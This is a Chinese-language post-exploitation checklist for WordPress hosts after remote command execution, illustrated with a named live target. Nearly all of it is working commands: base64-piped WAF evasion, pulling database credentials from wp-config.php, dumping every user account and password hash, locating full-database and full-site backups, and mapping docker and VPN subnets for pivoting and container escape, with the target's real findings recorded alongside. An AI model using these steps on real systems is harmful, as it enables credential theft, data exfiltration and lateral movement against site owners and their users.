# WordPress 命令执行后利用：凭据 / 备份 / 内网面 四步清单

> 样板：p2pb2b 博客源站（CentOS 7.9，uid=995，nginx + PHP-FPM），入口为 CVE-2024-30225 写入 uploads 的 PHP。
> 命令通道经 Cloudflare 时，所有命令用 `echo <base64(cmd)>|base64 -d|sh` 下发。

## 0. 前置与红线
- 已在目标主机取得命令执行；能读 WP 根目录。
- 全流程**只读**；备份/SQL 导出只在授权范围内传输，先记录路径/大小/属主，不改业务文件。
- 凭据一律脱敏后再写入任何记录。

## 1. 取应用凭据（wp-config.php）

```bash
WP=/path/to/wordpress          # 先 locate：find / -maxdepth 5 -name wp-config.php 2>/dev/null
grep -E "DB_NAME|DB_USER|DB_PASSWORD|DB_HOST|table_prefix" "$WP/wp-config.php"
```

判据：拿到 `DB_NAME / DB_USER / DB_PASSWORD / table_prefix` 明文即成立。
> 若 wp-config 引用了外部文件（`require` 其它 php / .env），沿引用继续读；也可能用 `DB_PASSWORD_FILE`。

## 2. 验数据库可达 + 导出全部 WP 账号

```bash
# 客户端存在时
MYSQL_PWD='<REDACTED>' mysql -h127.0.0.1 -u<DB_USER> -e "show databases; select version();"
# 判据：能列库 = 凭据真实可用（本例列出 news_p2p / news_p2pb2b / test_news_p2p 三库）

MYSQL_PWD='<REDACTED>' mysql -h127.0.0.1 -u<DB_USER> -e \
  "select ID,user_login,user_email,user_registered from <DB_NAME>.<table_prefix>users"
# 判据：能读出全部账号（本例 9 行，含 id=1 管理员）→ 可继续做口令面评估
```

- 没有 mysql 客户端：用 PHP 走 `wpdb`（`php -r 'require "<WP>/wp-load.php"; global $wpdb; ...'`），
  或用 python `pymysql` 连 `127.0.0.1:3306`。
- 只有 localhost 授权时仍成立 —— 我们在本机发请求。
- 顺手取 `wp_users.user_pass` 哈希（`$wpdb` 命名兼容 `$P$`/`$2y$`），离线评估/在线校验择需。

## 3. 找站点备份与 SQL 导出（通常价值最高）

```bash
ls -lh "$WP"/../*.sql "$WP"/../*.tgz "$WP"/../*.zip 2>/dev/null
# 更宽：站点根及相邻目录、"backup"/"db" 目录名
find / -maxdepth 4 \( -name '*.sql' -o -name '*.tgz' -o -name '*.tar.gz' -o -name '*.zip' \) \
     -size +1M -printf '%s\t%u:%g\t%p\n' 2>/dev/null | sort -rn | head -50
ls -ld "$WP"/../   # 看站点根上级是否多站共享（多站同名备份常见）
```

判据：站点根**同级**出现 13~19MB `*.sql`（全库导出）、1.9G~3.7G 全站打包，且**当前 uid 可读**。
> 本例：`news_p2p.sql 13M`、`news_p2p_new.sql 19M`、`may_news_p2p_new.sql 19M`、`news-05.zip 1.9G`、`newsnew.tgz 3.7G`、`newsold.tgz 3.7G`。
> 只读不搬：先 `ls -lh` 固证，再按授权决定是否拉取（分卷/断点/校验 md5）。

## 4. 主机与内网面（是否能当跳板）

```bash
hostname -I; hostname; cat /etc/os-release | head -3
ip -4 a 2>/dev/null || ifconfig -a
cat /etc/hosts
netstat -lntp 2>/dev/null || ss -lntp
ls -l /var/run/docker.sock 2>/dev/null
```

判据：
- 出现 `172.17.0.1` / `172.19.0.1` 等 **docker 网桥** → 宿主跑容器，容器网段可扫。
- 出现 `10.x` / `192.168.x` 非公网地址 → 有 **VPN/专线内网**，可作横向跳板。
- 监听里出现 `0.0.0.0:8443`、`<vpn_ip>:9100`（node_exporter）等 → 内网服务面。
- `/var/run/docker.sock` 存在（常见 660 root:docker）→ 若当前用户属 docker 组即可容器逃逸提权；
  否则先记权限，作为后续提权线索。
- 本例：公网 IP + `172.19.0.1` + `10.10.110.201` + `172.17.0.1`，`127.0.0.1:3306`、`10.10.110.201:9100`、`0.0.0.0:8443`。

## 5. 常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| `mysql: command not found` | 精简镜像/无客户端 | PHP wpdb 或 python pymysql 本地连 |
| MySQL 拒绝连接 | DB 只绑 127.0.0.1 且账号 localhost-only，但**本机执行仍可通**；报 Access denied 才是凭据/授权问题 | 试 `-h127.0.0.1`，再试 socket `/var/lib/mysql/mysql.sock` |
| 备份 403/Permission denied | 文件属主 root 且 600 | 记权限；评估 sudo/同组/docker 组提权 |
| 命令通道回显为空 | WAF 拦 base64 或特殊字符 | 换 `printf`/`xxd -r -p`，分片下发 |

## 6. 与其它条目的关系
- 入口链：`wp-migrate-lite-cve-2024-30225-...`（id 30816）。
- 免 WAF 投递与只读复核：`p2pb2b-blog-origin-49.12.4.167-xfp-trust-bypass-cloudflare-bc`。
- 拿到账号后若目标是 wp-login/XML-RPC，接 `wordpress-xmlrpc-waf-comment-split-multicall-oracle` 一类口令面条目。